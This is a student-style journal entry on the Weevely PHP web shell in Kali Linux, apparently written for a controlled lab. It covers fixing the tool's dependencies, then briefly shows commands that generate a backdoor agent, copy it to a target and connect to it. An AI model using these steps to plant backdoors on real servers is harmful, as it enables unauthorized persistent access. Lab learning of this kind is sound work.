# Purpose
This entry details the usage of the Weevely tool while reflecting on its use in practice.
***
# Weevely
The Weevely tool is a PHP Hypertext PreProcessor (PHP) web shell included in Kali Linux that provides a command-line interface (CLI) to interact with a compromised web server. Using post-exploitation techniques, it also creates a backdoor used for persistent remote access to the compromised component.

## Usage
When using Weevely on Kali Linux, it is important to ascertain that its dependencies are up to date. Otherwise, the tool's functionality can be broken. This [guide](https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d) was referenced to fix the tool for proper usage. The main steps to consider were:

1. Creating a dedicated folder in **/opt**

```
sudo mkdir /opt/weevely
sudo chown user:group /opt/weevely
```

2. Copying **/usr/share/weevely** to **/opt**

```cp -r /usr/share/weevely /opt/weevely/weevely-src```

3. Creating and activating a virtual environment

```
cd /opt/weevely
python3 -m venv .venv
source .venv/bin/activate
```

4. Installing the missing dependencies

```pip install mako pyyaml PySocks python-dateutil telnetlib3 setuptools prettytable```

5. Patching telnetlib

```echo "import telnetlib3 as telnetlib" > .venv/lib/python3.13/site-packages/telnetlib.py```

6. Testing Weevely Manually

```python /opt/weevely/weevely-src/weevely.py <URL> <password>```

Before this, I had created a PHP agent, uploaded it to a Linux target, and carried on a session with Weevely to access the compromised system.

```
weevely generate <password> agent.php
scp agent.php user@remote_IP:~
```

Then using Weevely, I could run it against a URL with the password of a user to access.

## Reflection
I found the use of Weevely to be straightforward and handy for learning about post-exploitation in a controlled environment. The issue with the dependencies was a setback, but the solution worked as intended and made using the tool smooth. I also thought that the use of Weevely with other tools like Wireshark was very insightful for understanding how it can monitor these sessions and affect the display of Transmission Control Protocol (TCP) streams---whether clear-text or encrypted.

I do like that the formatting of a Weevely session compared to a session established by a PHP shell is more cleaner and better replicates the appearance of the actual terminal on the compromised system. Using Weevely was a unique experience and constructive for learning further about post-exploitation and remote administration.